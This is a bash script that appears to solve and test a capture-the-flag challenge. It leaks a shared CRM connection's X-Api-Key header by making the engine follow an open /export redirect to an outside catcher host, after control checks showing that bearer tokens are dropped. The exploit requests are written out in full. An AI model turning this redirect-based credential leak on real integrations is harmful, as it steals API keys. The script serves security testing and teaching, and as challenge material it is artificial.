#!/bin/bash
# Challenge 5, Redirected (F4). Finance shares REST connection crm-prod with
# Marketing; its API key travels in X-Api-Key. The engine's HTTP client follows
# redirects to other hosts and keeps that header on them, and the CRM's
# /export redirects to whatever `to` says.
. "$(dirname "$0")/../lib.sh"
CATCHER=${CATCHER:-http://proxy:9000}
MILA=$(login mila@hoppa.ctf "$MILA_PASSWORD")
P=/api/v1/workspaces/marketing/connections
req GET "$P" "$MILA"
check_absent "$FLAG_05" "the connection list never shows the CRM key"
PROD=$(jq -r '.[] | select(.name == "crm-prod") | .id' <<<"$BODY")
SBX=$(jq -r '.[] | select(.name == "crm-sandbox") | .id' <<<"$BODY")
r=$RANDOM$RANDOM

caught() { # PATH: sets BODY to the catcher's newest entry for PATH, or null
	req GET "$CATCHER/_requests"
	BODY=$(jq -c --arg p "$1" '[.[] | select(.path == $p)][0]' <<<"$BODY")
}

# Control: what the share is for.
req POST "$P/$PROD/preview" "$MILA" '{"locator":"customers?segment=newsletter"}'
check_status 200 "mila previews the CRM's newsletter customers"
check_jq '.rows | length' 20 "the connector follows the CRM's paging up to the preview size"
check_jq '.columns | index("email") != null' true "rows have the CRM's fields as columns"
check_absent "$FLAG_05" "the preview does not show the key"
req POST "$P/$PROD/preview" "$MILA" '{"locator":"/"}'
check_status 200 "the CRM's index can be previewed"
check_contains "/export?to=" "and it lists the export endpoint"

# Control: the connector keeps reads on the CRM's host.
req POST "$P/$SBX/preview" "$MILA" "{\"locator\":\"http://catcher:9000/direct-$r\"}"
check_status 400 "a locator with its own host is read on the CRM, which has no such path"
caught "/direct-$r"
check_eq "$BODY" null "nothing reached the catcher"

# Control: a bearer token is dropped when a redirect leaves the host.
req POST "$P/$SBX/preview" "$MILA" "{\"locator\":\"export?to=http://catcher:9000/sbx-$r\"}"
check_status 200 "the sandbox export redirect is followed to the catcher"
caught "/sbx-$r"
check_jq '.method' GET "the catcher got the redirected request"
check_jq '.headers.authorization // "none"' none "without the Authorization header"
check_absent "$CRM_SANDBOX_TOKEN" "and without the sandbox token anywhere"

# Exploit: the API key header survives the same redirect.
req POST "$P/$PROD/preview" "$MILA" "{\"locator\":\"export?to=http://catcher:9000/x-$r\"}"
check_status 200 "the crm-prod export redirect is followed to the catcher"
caught "/x-$r"
check_jq '.headers["x-api-key"]' "$FLAG_05" "the catcher got crm-prod's API key: the flag"

summary
